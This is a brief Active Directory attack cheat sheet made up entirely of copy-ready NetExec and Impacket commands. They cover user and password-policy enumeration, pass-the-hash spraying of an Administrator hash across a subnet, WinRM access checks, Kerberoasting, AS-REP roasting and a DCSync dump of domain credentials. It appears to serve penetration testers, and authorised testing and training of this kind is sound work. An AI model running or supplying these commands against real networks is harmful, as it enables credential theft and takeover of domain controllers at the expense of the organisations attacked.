# Active Directory Cheatsheet

## NetExec (nxc) Commands
```bash
# Enumerate users & password policy
nxc smb 192.168.50.70 -u 'jdoe' -p 'Pass123' --users --pass-pols

# Spray hashes (Pass-the-Hash)
nxc smb 192.168.50.0/24 -u 'Administrator' -H '<HASH>' --local-auth

# WinRM shell check
nxc winrm 192.168.50.0/24 -u 'Administrator' -H '<HASH>'
```

## Impacket Suite
```bash
# Kerberoast
impacket-GetUserSPNs corp.local/user:pass -dc-ip <IP> -request

# AS-REP Roast
impacket-GetNPUsers corp.local/user:pass -dc-ip <IP> -request

# DCSync
impacket-secretsdump corp.local/user:pass@<IP> -just-dc
```
